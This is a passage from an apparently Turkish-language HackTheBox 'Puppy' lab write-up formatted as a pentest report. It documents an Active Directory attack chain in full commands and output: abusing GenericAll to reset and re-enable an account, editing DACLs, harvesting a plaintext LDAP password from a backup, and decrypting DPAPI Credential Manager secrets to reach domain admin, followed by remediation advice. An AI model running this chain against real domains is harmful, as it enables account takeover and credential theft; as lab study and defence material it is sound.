[*] A TGT can now be obtained with https://github.com/dirkjanm/PKINITtools
```

**Etki:** Shadow Credentials saldırısı başarıyla uygulandı — `adam.silver`'ın `msDS-KeyCredentialLink` özniteliğine bizim kontrolümüzdeki bir sertifika eklendi. Normalde bu sertifika ile PKINIT üzerinden TGT alıp NT hash çekebiliriz (TombWatcher yazımızdaki `certipy-ad shadow auto`'nun yaptığına benzer bir mantık), ancak burada ortamın Kerberos saat kayması sorunu nedeniyle PKINIT adımı tutarlı şekilde başarısız oldu ve bu dosyalar (`YRcXgeXu.pfx` vb.) üretildi ama PKINITtools ile TGT alım adımı bu angajmanda tamamlanamadı.

```bash
ls
```
```text
dc_shadow_cert.pem  dc_shadow.pfx  dc_shadow_priv.pem  __init__.py  pywhisker.py  YRcXgeXu_cert.pem  YRcXgeXu.pfx  YRcXgeXu_priv.pem
```

**Yorum:** PFX dosyası üretildi fakat üzerinden pratik bir kimlik doğrulama akışı kurulamadığı için, `GenericAll` yetkisini daha doğrudan bir yoldan — klasik parola sıfırlama ve DACL/hesap durumu manipülasyonu ile — istismar etmeye karar verdik.

---

### 4.7 Bulgu #6 — GenericAll'un Doğrudan İstismarı: Parola Sıfırlama, DACL ve userAccountControl Düzeltmesi

**Adım 1 — `net rpc password` ile doğrudan parola sıfırlama:**

```bash
net rpc password "adam.silver" 'NewP@ssword2024!' -U 'puppy.htb/ant.edwards%Antman2025!' -S 10.129.232.75
```

```bash
nxc smb 10.129.232.75 -u 'adam.silver' -p 'NewP@ssword2024!'
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\adam.silver:NewP@ssword2024! STATUS_ACCOUNT_DISABLED 
```

**Yorum:** Parola sıfırlama başarılı oldu ama hesap **devre dışı (`STATUS_ACCOUNT_DISABLED`)**! Yani `adam.silver` hesabı AD'de disabled durumda duruyor — bu, box tasarımının bir parçası olarak ek bir adım daha gerektiriyor: hesabı etkinleştirmek.

```bash
nxc winrm 10.129.232.75 -u 'adam.silver' -p 'NewP@ssword2024!'
```
```text
WINRM       10.129.232.75   5985   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:PUPPY.HTB) 
WINRM       10.129.232.75   5985   DC               [-] PUPPY.HTB\adam.silver:NewP@ssword2024!
```

**Adım 2 — DACL üzerinde doğrudan kontrol sağlamak (ihtiyaç halinde ek yetki için):**

```bash
impacket-dacledit -action write -rights FullControl -principal 'ant.edwards' -target 'adam.silver' 'puppy.htb/ant.edwards:Antman2025!' -dc-ip 10.129.232.75
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

/usr/share/doc/python3-impacket/examples/dacledit.py:390: DeprecationWarning: codecs.open() is deprecated. Use open() instead.
  with codecs.open(self.filename, 'w', 'utf-8') as outfile:
[*] DACL backed up to dacledit-20261212-130114.bak
[*] DACL modified successfully!
```

**Yorum:** `impacket-dacledit`, `adam.silver`'ın DACL'sine `ant.edwards` için açık bir `FullControl` ACE'i ekledi ve mevcut DACL'yi geri dönüş için bir `.bak` dosyasına yedekledi (iyi bir operasyonel güvenlik pratiği — orijinal izinler değişiklik öncesi kaydediliyor).

**Adım 3 — hesabın etkinleştirilmesi (`userAccountControl` değerinin düzeltilmesi):**

```bash
bloodyad -u 'ant.edwards' -p 'Antman2025!' -d puppy.htb --host DC.puppy.htb --dc-ip 10.129.232.75 set object 'adam.silver' userAccountControl -v '512'
```
```text
[+] adam.silver's userAccountControl has been updated
```

**Teknik not:** `userAccountControl` değeri **512** (`0x200`), standart bir **NORMAL_ACCOUNT** (etkin, kilitli değil) bayrağına karşılık geliyor. Hesap muhtemelen `514` (512 + 2, `ACCOUNTDISABLE` biti set) durumundaydı; bu değeri `512` yaparak `ACCOUNTDISABLE` bitini temizleyip hesabı etkinleştirdik.

**Doğrulama — Kerberos ile ilk deneme (saat kayması nedeniyle başarısız):**

```bash
nxc smb 10.129.232.75 -u 'adam.silver' -p 'NewP@ssword2024!' -k
```
```text
SMB         10.129.232.75   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.HTB) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.232.75   445    DC               [-] PUPPY.HTB\adam.silver:NewP@ssword2024! KRB_AP_ERR_SKEW 
```

```bash
nxc winrm 10.129.232.75 -u 'adam.silver' -p 'NewP@ssword2024!' -k
```
```text
WINRM       10.129.232.75   5985   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:PUPPY.HTB) 
```

**NTLM ile (Kerberos bayrağı olmadan) doğrulama — başarılı:**

```bash
nxc winrm 10.129.232.75 -u 'adam.silver' -p 'NewP@ssword2024!'
```
```text
WINRM       10.129.232.75   5985   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:PUPPY.HTB) 
WINRM       10.129.232.75   5985   DC               [+] PUPPY.HTB\adam.silver:NewP@ssword2024! (Pwn3d!)
```

**Etki:** `adam.silver` hesabı artık hem parolası bilinen hem de etkin durumda, WinRM erişimi `Pwn3d!` ile doğrulandı.

---

### 4.8 User Flag ve C:\Backups Keşfi

```bash
evil-winrm -i 10.129.232.75 -u 'adam.silver' -p 'NewP@ssword2024!'
```
```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\adam.silver\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\adam.silver\Desktop> ls


    Directory: C:\Users\adam.silver\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         2/28/2025  12:31 PM           2312 Microsoft Edge.lnk
-ar---        12/12/2026   4:16 PM             34 user.txt


*Evil-WinRM* PS C:\Users\adam.silver\Desktop> cat user.txt
314048b7dc12cdcccb567b6436bf02da
```

**User Flag:** `314048b7dc12cdcccb567b6436bf02da`

**Dosya sisteminde ek loot aranması:**

```powershell
cd C:\
ls
```
```text
    Directory: C:\

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          5/9/2025  10:48 AM                Backups
d-----         5/12/2025   5:21 PM                inetpub
d-----          5/8/2021   1:20 AM                PerfLogs
d-r---         7/24/2025  12:30 PM                Program Files
d-----          5/8/2021   2:40 AM                Program Files (x86)
d-----          3/8/2025   9:00 AM                StorageReports
d-r---          3/8/2025   8:52 AM                Users
d-----         5/13/2025   4:40 PM                Windows
```

**Yorum:** `C:\Backups` dikkat çekiyor — Windows kurulumlarında standart bir dizin değil.

```powershell
cd Backups
ls
```
```text
    Directory: C:\Backups

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----          3/8/2025   8:22 AM        4639546 site-backup-2024-12-30.zip
```

```powershell
download site-backup-2024-12-30.zip
```
```text
Info: Downloading C:\Backups\site-backup-2024-12-30.zip to site-backup-2024-12-30.zip

Info: Download successful!
```

---

### 4.9 Bulgu #7 — Site Yedeğinden LDAP Bind Kimlik Bilgisi Sızıntısı

```bash
unzip site-backup-2024-12-30.zip
```
```text
Archive:  site-backup-2024-12-30.zip
   creating: puppy/
  inflating: puppy/nms-auth-config.xml.bak  
   creating: puppy/images/
  inflating: puppy/images/banner.jpg  
  inflating: puppy/images/jamie.jpg  
  inflating: puppy/images/antony.jpg  
  inflating: puppy/images/adam.jpg   
  inflating: puppy/images/Levi.jpg   
   creating: puppy/assets/
   creating: puppy/assets/js/
  inflating: puppy/assets/js/jquery.scrolly.min.js  
  inflating: puppy/assets/js/util.js  
  inflating: puppy/assets/js/breakpoints.min.js  
  inflating: puppy/assets/js/jquery.min.js  
  inflating: puppy/assets/js/main.js  
  inflating: puppy/assets/js/jquery.dropotron.min.js  
  inflating: puppy/assets/js/browser.min.js  
   creating: puppy/assets/webfonts/
  inflating: puppy/assets/webfonts/fa-regular-400.eot  
  inflating: puppy/assets/webfonts/fa-solid-900.svg  
  inflating: puppy/assets/webfonts/fa-solid-900.ttf  
  inflating: puppy/assets/webfonts/fa-solid-900.woff2  
  inflating: puppy/assets/webfonts/fa-brands-400.svg  
  inflating: puppy/assets/webfonts/fa-solid-900.woff  
  inflating: puppy/assets/webfonts/fa-solid-900.eot  
  inflating: puppy/assets/webfonts/fa-regular-400.ttf  
 extracting: puppy/assets/webfonts/fa-regular-400.woff2  
  inflating: puppy/assets/webfonts/fa-regular-400.svg  
  inflating: puppy/assets/webfonts/fa-brands-400.eot  
  inflating: puppy/assets/webfonts/fa-brands-400.woff  
  inflating: puppy/assets/webfonts/fa-brands-400.ttf  
  inflating: puppy/assets/webfonts/fa-brands-400.woff2  
  inflating: puppy/assets/webfonts/fa-regular-400.woff  
   creating: puppy/assets/css/
  inflating: puppy/assets/css/main.css  
   creating: puppy/assets/css/images/
  inflating: puppy/assets/css/images/overlay.png  
  inflating: puppy/assets/css/images/highlight.png  
  inflating: puppy/assets/css/fontawesome-all.min.css  
   creating: puppy/assets/sass/
  inflating: puppy/assets/sass/main.scss  
   creating: puppy/assets/sass/libs/
  inflating: puppy/assets/sass/libs/_vendor.scss  
  inflating: puppy/assets/sass/libs/_functions.scss  
  inflating: puppy/assets/sass/libs/_html-grid.scss  
  inflating: puppy/assets/sass/libs/_vars.scss  
  inflating: puppy/assets/sass/libs/_breakpoints.scss  
  inflating: puppy/assets/sass/libs/_mixins.scss  
  inflating: puppy/index.html 
```

**Yorum:** Standart statik bir kurumsal site arşivi (html/css/js) — ama içindeki `nms-auth-config.xml.bak` dosya adı "network management system auth config" gibi duruyor ve `.bak` uzantısı, aktif olmayan ama gözden kaçmış bir yapılandırma dosyası olduğuna işaret ediyor.

```bash
cat nms-auth-config.xml.bak
```
```text
<?xml version="1.0" encoding="UTF-8"?>
<ldap-config>
    <server>
        <host>DC.PUPPY.HTB</host>
        <port>389</port>
        <base-dn>dc=PUPPY,dc=HTB</base-dn>
        <bind-dn>cn=steph.cooper,dc=puppy,dc=htb</bind-dn>
        <bind-password>ChefSteph2025!</bind-password>
    </server>
    <user-attributes>
        <attribute name="username" ldap-attribute="uid" />
        <attribute name="firstName" ldap-attribute="givenName" />
        <attribute name="lastName" ldap-attribute="sn" />
        <attribute name="email" ldap-attribute="mail" />
    </user-attributes>
    <group-attributes>
        <attribute name="groupName" ldap-attribute="cn" />
        <attribute name="groupMember" ldap-attribute="member" />
    </group-attributes>
    <search-filter>
        <filter>(&(objectClass=person)(uid=%s))</filter>
    </search-filter>
</ldap-config>
```

**Etki:** Bu dosya, bir üçüncü parti sistemin (network management vb.) LDAP'a bağlanmak için kullandığı **servis hesabı** kimlik bilgilerini açık metin olarak barındırıyor: **`steph.cooper : ChefSteph2025!`**. Bu, klasik bir "uygulama entegrasyonu için oluşturulan servis hesabının normal bir kullanıcı hesabıymış gibi kullanılması" senaryosu.

---

### 4.10 Bulgu #8 — steph.cooper Erişimi ve Lokal Yetki Analizi

```bash
evil-winrm -i 10.129.232.75 -u 'steph.cooper' -p 'ChefSteph2025!'
```
```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\steph.cooper\Documents> cd ..
*Evil-WinRM* PS C:\Users\steph.cooper> ls -force
```
```text
    Directory: C:\Users\steph.cooper

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-r---          3/8/2025   7:40 AM                3D Objects
d--h--         2/19/2025   4:25 AM                AppData
d--hsl         2/19/2025   4:25 AM                Application Data
d-r---          3/8/2025   7:40 AM                Contacts
d--hsl         2/19/2025   4:25 AM                Cookies
d-r---          3/8/2025   7:40 AM                Desktop
d-r---          3/8/2025   7:40 AM                Documents
d-r---          3/8/2025   7:40 AM                Downloads
d-r---          3/8/2025   7:40 AM                Favorites
d-r---          3/8/2025   7:40 AM                Links
d--hsl         2/19/2025   4:25 AM                Local Settings
d-r---          3/8/2025   7:40 AM                Music
d--hsl         2/19/2025   4:25 AM                My Documents
d--hsl         2/19/2025   4:25 AM                NetHood
d-r---          3/8/2025   7:40 AM                Pictures
d--hsl         2/19/2025   4:25 AM                PrintHood
d--hsl         2/19/2025   4:25 AM                Recent
d-r---          3/8/2025   7:40 AM                Saved Games
d--hsl         2/19/2025   4:25 AM                SendTo
d--hsl         2/19/2025   4:25 AM                Start Menu
d--hsl         2/19/2025   4:25 AM                Templates
d-r---          3/8/2025   7:40 AM                Videos
-a-h--         3/14/2025   2:03 PM         786432 NTUSER.DAT
-a-hs-         2/19/2025   4:25 AM         131072 ntuser.dat.LOG1
-a-hs-         2/19/2025   4:25 AM         203776 ntuser.dat.LOG2
-a-hs-         2/19/2025   4:26 AM          65536 NTUSER.DAT{c76cbcdb-afc9-11eb-8234-000d3aa6d50e}.TM.blf
-a-hs-         2/19/2025   4:25 AM         524288 NTUSER.DAT{c76cbcdb-afc9-11eb-8234-000d3aa6d50e}.TMContainer00000000000000000001.regtrans-ms
-a-hs-         2/19/2025   4:25 AM         524288 NTUSER.DAT{c76cbcdb-afc9-11eb-8234-000d3aa6d50e}.TMContainer00000000000000000002.regtrans-ms
---hs-         2/19/2025   4:25 AM             20 ntuser.ini
```

**Yerel yetki/zafiyet taraması (`.wp.exe` adlı yerleşik bir enumeration aracı ile):**

```powershell
cd AppData
.\.wp.exe
```

**Araç çıktısından çıkarılan kritik bulgular:**

- **`steph.cooper_adm` kullanıcısı:** Çıktıda `steph.cooper_adm` adında bir **Administrator** tipi hesap görünüyor. Bu, box'ın tasarımı gereği `steph.cooper`'ın bağlantılı olduğu yetkili hesap.
- **Yetkiler:** `steph.cooper`'ın `SeMachineAccountPrivilege`'ı var ama `SeImpersonatePrivilege`'ı **yok** — yani GodPotato gibi potato ailesi token impersonation araçları bu kullanıcıyla çalışmaz.
- **Registry izinleri:** `HKLM\software\microsoft\windows nt\currentversion\image file execution options` üzerinde **TakeOwnership** yetkisi var (bu angajmanda kullanılmadı, ama not edildi).
- **Servisler:** `ddpsvc`, `ddpvssvc` gibi servislerin yolları tırnaksız (unquoted service path) — potansiyel bir zafiyet ama yazma izni teyit edilmedi.
- **GPO/Registry:** `HKLM\Software\Microsoft\Active Setup\Installed Components\{2C7339CF...}` altında `Users` grubunun yazma izni var — potansiyel bir GPO zafiyeti, ancak bu zincirde kullanılmadı.

**Karar:** `steph.cooper_adm`'a ulaşmanın en doğrudan yolu, `steph.cooper`'ın kimlik bilgilerinin bir yerde (Credential Manager, DPAPI korumalı dosyalar) saklanıp saklanmadığını kontrol etmek.

---

### 4.11 Bulgu #9 — DPAPI Korumalı Credential Manager Girdisinin Çözülmesi

```powershell
dir C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect -Force
dir C:\Users\steph.cooper\AppData\Local\Microsoft\Credentials -Force
dir C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials -Force
```
```text
    Directory: C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d---s-         2/23/2025   2:36 PM                S-1-5-21-1487982659-1829050783-2281216199-1107
-a-hs-          3/8/2025   7:40 AM             24 CREDHIST
-a-hs-          3/8/2025   7:40 AM             76 SYNCHIST


    Directory: C:\Users\steph.cooper\AppData\Local\Microsoft\Credentials

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a-hs-          3/8/2025   8:14 AM          11068 DFBE70A7E5CC19A398EBF1B96859CE5D


    Directory: C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a-hs-          3/8/2025   7:54 AM            414 C8D69EBE9A43E9DEBF6B5FBD48B521B9
```

**Yorum:** Üç önemli klasör tespit edildi:
- **`...\Protect\<SID>`:** Kullanıcının **DPAPI masterkey**'lerini barındırıyor. `<SID>` (`S-1-5-21-1487982659-1829050783-2281216199-1107`), masterkey dosyasını tanımlamak için gerekiyor.
- **`Roaming\Microsoft\Credentials`:** Windows **Credential Manager**'ın "roaming" (domain hesabıyla taşınabilen) kimlik bilgisi blob'larını tutuyor.

Credential dosyasının içeriğini inceliyoruz:

```powershell
cd C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials
ls -force
```
```text
    Directory: C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a-hs-          3/8/2025   7:54 AM            414 C8D69EBE9A43E9DEBF6B5FBD48B521B9
```

```powershell
download C8D69EBE9A43E9DEBF6B5FBD48B521B9
```
```text
Info: Downloading C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials\C8D69EBE9A43E9DEBF6B5FBD48B521B9 to C8D69EBE9A43E9DEBF6B5FBD48B521B9
```

**Dosyayı base64'e çevirerek içeriğini doğrulama (indirmenin bozulmadığını teyit etmek için):**

```powershell
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials\C8D69EBE9A43E9DEBF6B5FBD48B521B9"))
```
```text
AQAAAJIBAAAAAAAAAQAAANCMnd8BFdERjHoAwE/Cl+sBAAAAEiRqVXUSz0y3IeagtPkEBwAAACA6AAAARQBuAHQAZQByAHAAcgBpAHMAZQAgAEMAcgBlAGQAZQBuAHQAaQBhAGwAIABEAGEAdABhAA0ACgAAAANmAADAAAAAEAAAAHEb7RgOmv+9Na4Okf93s5UAAAAABIAAAKAAAAAQAAAACtD/ejPwVzLZOMdWJSHNcNAAAAAxXrMDYlY3P7k8AxWLBmmyKBrAVVGhfnfVrkzLQu2ABNeu0R62bEFJ0CdfcBONlj8Jg2mtcVXXWuYPSiVDse/sOudQSf3ZGmYhCz21A8c6JCGLjWuS78fQnyLW5RVLLzZp2+6gEcSU1EsxFdHCp9cT1fHIHl0cXbIvGtfUdeIcxPq/nN5PY8TR3T8i7rw1h5fEzlCX7IFzIu0avyGPnrIDNgButIkHWX+xjrzWKXGEiGrMkbgiRvfdwFxb/XrET9Op8oGxLkI6Mr8QmFZbjS41FAAAADqxkFzw7vbQSYX1LftJiaf2waSc
```

**`<SID>` dizinine geçip masterkey dosyasını da indiriyoruz:**

```powershell
cd C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2281216199-1107
ls -force
```
```text
    Directory: C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2281216199-1107

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a-hs-          3/8/2025   7:40 AM            740 556a2412-1275-4ccf-b721-e6a0b4f90407
-a-hs-         2/23/2025   2:36 PM             24 Preferred
```

```powershell
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2281216199-1107\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```
```text
AgAAAAAAAAAAAAAANQA1ADYAYQAyADQAMQAyAC0AMQAyADcANQAtADQAYwBjAGYALQBiADcAMgAxAC0AZQA2AGEAMABiADQAZgA5ADAANAAwADcAAABqVXUSz0wAAAAAiAAAAAAAAABoAAAAAAAAAAAAAAAAAAAAdAEAAAAAAAACAAAAsj8xITRBgEgAZOArghULmlBGAAAJgAAAA2YAAPtTG5NorNzxhcfx4/jYgxj+JK0HBHMu8jL7YmpQvLiX7P3r8JgmUe6u9jRlDDjMOHDoZvKzrgIlOUbC0tm4g/4fwFIfMWBq0/fLkFUoEUWvl1/BQlIKAYfIoVXIhNRtc+KnqjXV7w+BAgAAAIIHeThOAhE+Lw/NTnPdszJQRgAACYAAAANmAAAnsQrcWYkrgMd0xLdAjCF9uEuKC2mzsDC0a8AOxgQxR93gmJxhUmVWDQ3j7+LCRX6JWd1L/NlzkmxDehild6MtoO3nd90f5dACAAAAAAEAAFgAAADzFsU+FoA2QrrPuakOpQmSSMbe5Djd8l+4J8uoHSit4+e1BHJIbO28uwtyRxl2Q7tk6e/jjlqROSxDoQUHc37jjVtn4SVdouDfm52kzZT2VheO6A0DqjDlEB19Qbzn9BTpGG4y7P8GuGyN81sbNoLN84yWe1mA15CSZPHx8frov6YwdLQEg7H8vyv9ZieGhBRwvpvp4gTur0SWGamc7WN590w8Vp98J1n3t3TF8H2otXCjnpM9m6exMiTfWpTWfN9FFiL2aC7Gzr/FamzlMQ5E5QAnk63b2T/dMJnp5oIU8cDPq+RCVRSxcdAgUOAZMxPs9Cc7BUD+ERVTMUi/Jp7MlVgK1cIeipAl/gZz5asyOJnbThLa2ylLAf0vaWZGPFQWaIRfc8ni2iVkUlgCO7bI9YDIwDyTGQw0Yz/vRE/EJvtB4bCJdW+Ecnk8TUbok3SGQoExL3I5Tm2a/F6/oscc9YlciWKEmqQ=
```

**Etki:** Hem credential blob'u hem de masterkey dosyası byte seviyesinde (`evil-winrm`'in `download` komutu üzerinden) başarıyla elde edildi. İki dosya da **DPAPI (Data Protection API)** ile şifreli ve kullanıcının parolasından türetilen bir anahtarla çözülebilir.

**Masterkey'in `steph.cooper`'ın parolasıyla çözülmesi:**

```bash
impacket-dpapi masterkey -file masterkey -sid S-1-5-21-1487982659-1829050783-2281216199-1107 -password 'ChefSteph2025!'
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[MASTERKEYFILE]
Version     :        2 (2)
Guid        : 556a2412-1275-4ccf-b721-e6a0b4f90407
Flags       :        0 (0)
Policy      : 4ccf1275 (1288639093)
MasterKeyLen: 00000088 (136)
BackupKeyLen: 00000068 (104)
CredHistLen : 00000000 (0)
DomainKeyLen: 00000174 (372)

Decrypted key with User Key (MD4 protected)
Decrypted key: 0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b31cdb7abad28408d8d9cbfdcaf319e9c84
```

**Etki:** Masterkey başarıyla çözüldü — `steph.cooper`'ın parolası, DPAPI'nin "User Key" (kullanıcının NTLM hash'inden türetilen) koruma yöntemiyle eşleşti ve ham şifreleme anahtarı elde edildi.

**Bu anahtarla credential blob'unun çözülmesi:**

```bash
impacket-dpapi credential -file cred_local.bin -key 0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b31cdb7abad28408d8d9cbfdcaf319e9c84
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[CREDENTIAL]
LastWritten : 2025-03-08 15:54:29+00:00
Flags       : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
Persist     : 0x00000003 (CRED_PERSIST_ENTERPRISE)
Type        : 0x00000002 (CRED_TYPE_DOMAIN_PASSWORD)
Target      : Domain:target=PUPPY.HTB
Description : 
Unknown     : 
Username    : steph.cooper_adm
Unknown     : FivethChipOnItsWay2025!
```

**Etki:** `steph.cooper`'ın Windows Credential Manager'ında, **"Enterprise" kalıcılıkla** (domain genelinde taşınabilir) saklanmış bir **domain parolası girdisi** bulundu ve çözüldü: **`steph.cooper_adm : FivethChipOnItsWay2025!`**. Bu, `steph.cooper`'ın muhtemelen günlük işlerinde `runas` benzeri bir yöntemle `steph.cooper_adm` hesabına geçtiğini ve Windows'un bu kimlik bilgisini "beni hatırla" mantığıyla DPAPI ile şifreleyip sakladığını gösteriyor.

---

### 4.12 Root Flag — steph.cooper_adm ile Domain Admin Erişimi

```bash
evil-winrm -i puppy.htb -u steph.cooper_adm -p 'FivethChipOnItsWay2025!'
```
```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\steph.cooper_adm\Documents> cd ../../..
*Evil-WinRM* PS C:\> ls


    Directory: C:\

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          5/9/2025  10:48 AM                Backups
d-----         5/12/2025   5:21 PM                inetpub
d-----          5/8/2021   1:20 AM                PerfLogs
d-r---         7/24/2025  12:30 PM                Program Files
d-----          5/8/2021   2:40 AM                Program Files (x86)
d-----          3/8/2025   9:00 AM                StorageReports
d-r---        12/12/2026   5:43 PM                Users
d-----         5/13/2025   4:40 PM                Windows


*Evil-WinRM* PS C:\> whoami
puppy\steph.cooper_adm
```

```powershell
cd Users
ls
```
```text
    Directory: C:\Users

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          3/3/2025   8:26 AM                adam.silver
d-----         3/11/2025   9:14 PM                Administrator
d-----          3/8/2025   8:52 AM                ant.edwards
d-r---         2/19/2025  11:34 AM                Public
d-----          3/8/2025   7:40 AM                steph.cooper
d-----        12/12/2026   5:43 PM                steph.cooper_adm
```

```powershell
cd Administrator
cd Desktop
ls
```
```text
    Directory: C:\Users\Administrator\Desktop

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---        12/12/2026   4:16 PM             34 root.txt
```

```powershell
cat root.txt
```
```text
225203310670156a26b77c0506e88f1a
```

**Etki:** `steph.cooper_adm` hesabı, `Administrator`'ın masaüstüne doğrudan erişebiliyor — bu, hesabın gerçekten Domain Admin (veya eşdeğeri) yetkisine sahip olduğunu doğruluyor.

**Root Flag:** `225203310670156a26b77c0506e88f1a`

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | `levi.james ∈ Developers` grubu | `DEV` paylaşımına erişim |
| 2 | `DEV` paylaşımında parola yöneticisi dosyası (`recovery.kdbx`) | KeePass veritabanının kırılması, 5 kullanıcı parolasının sızdırılması |
| 3 | KeePass parolasının `ant.edwards` ile eşleşmesi (credential reuse) | `ant.edwards` hesabının ele geçirilmesi |
| 4 | `ant.edwards ∈ SENIOR DEVS → GenericAll → adam.silver` | `adam.silver`'ın parolasının sıfırlanması, DACL ve `userAccountControl` manipülasyonu (User Flag) |
| 5 | `C:\Backups\site-backup-2024-12-30.zip` içindeki açık metin LDAP bind parolası | `steph.cooper` hesabının ele geçirilmesi |
| 6 | DPAPI korumalı Credential Manager girdisi | `steph.cooper_adm` parolasının çözülmesi (Root Flag) |

**Genel Sonuç:** Zincirin tamamı, **yazılabilir bir paylaşımda unutulmuş bir parola veritabanı, aşırı geniş grup ACL'leri (GenericAll), bir yedek arşivinde saklanan açık metin servis hesabı kimlik bilgisi ve DPAPI ile korunan ama kullanıcı parolası bilindiğinde çözülebilir bir Credential Manager girdisinin** birleşiminden oluşuyor; hiçbir bellek bozulması tabanlı exploit kullanılmadı.

---

## 6. Remediation / Mitigation Önerileri

1. **Parola Yöneticisi Dosyalarının Paylaşımlardan Uzak Tutulması:** `.kdbx` gibi parola veritabanı dosyaları hiçbir koşulda SMB paylaşımlarında saklanmamalı; bu angajmanda görüldüğü gibi, güçlü görünen bir ana parola bile (`liverpool` gibi basit bir kelime oldu) kaba kuvvetle kırılabiliyor.
2. **Parola Tekrar Kullanımının Önlenmesi:** Kullanıcıların kişisel parola yöneticilerindeki parolaları gerçek domain hesaplarında kullanması (`ant.edwards` örneğinde olduğu gibi) merkezi bir politika ve farkındalık eğitimiyle engellenmeli.
3. **ACL Zincirlerinin Düzenli Denetimi:** `SENIOR DEVS → GenericAll → adam.silver` gibi gruplar arası aşırı geniş haklar BloodHound ile düzenli taranmalı; `GenericAll` gibi haklar yalnızca gerçekten gerekli olan, en az ayrıcalıklı yapılandırmalarla verilmeli.
4. **Devre Dışı Hesapların Yönetimi:** `adam.silver` gibi devre dışı bırakılmış hesaplar üzerinde hâlâ `GenericAll` gibi haklar bulunması ve bu hesapların `userAccountControl` değerinin bir saldırgan tarafından değiştirilebilmesi, hesap yaşam döngüsü yönetiminin gözden geçirilmesi gerektiğini gösteriyor.
5. **Yedek Arşivlerinde Kimlik Bilgisi Temizliği:** Site/sistem yedekleri (`site-backup-*.zip` gibi) alınırken, içlerindeki `.bak` konfigürasyon dosyalarında kalan açık metin kimlik bilgileri (LDAP bind parolaları gibi) temizlenmeli; yedekler mümkünse şifrelenmeli ve erişim en az ayrıcalıklı prensibe göre kısıtlanmalı.
6. **Servis Hesaplarının Ayrıştırılması:** `steph.cooper` gibi bir kullanıcı hesabının, bir üçüncü parti sistemin (NMS) LDAP bind hesabı olarak da kullanılması, servis hesabı ile kullanıcı hesabı ayrımının yapılmadığını gösteriyor; her entegrasyon için ayrı, düşük ayrıcalıklı, yalnızca okuma izinli bir servis hesabı tanımlanmalı.
7. **DPAPI/Credential Manager Kullanımının Kısıtlanması:** "Enterprise" kalıcılıkla (domain genelinde taşınabilir) kaydedilen kimlik bilgileri, kullanıcı parolası ele geçirildiğinde ikincil bir hesabın da (`steph.cooper_adm`) otomatik olarak ifşa olmasına neden oluyor; yöneticiler günlük hesaplarında ayrıcalıklı hesaplara "beni hatırla" ile geçiş yapmaktan kaçınmalı, bunun yerine PAM (Privileged Access Management) çözümleri veya just-in-time admin erişimi kullanılmalı.
8. **Tier Modeli Uygulaması:** `steph.cooper_adm` gibi ayrı yönetici hesapları doğru bir Tier-0/Tier-1 ayrımıyla kullanılmalı; bu hesapların kimlik bilgileri hiçbir koşulda normal kullanıcı oturumlarının DPAPI mağazasında kalıcı olarak saklanmamalı.

---

## 7. Appendix

### A. Kullanılan Araçlar
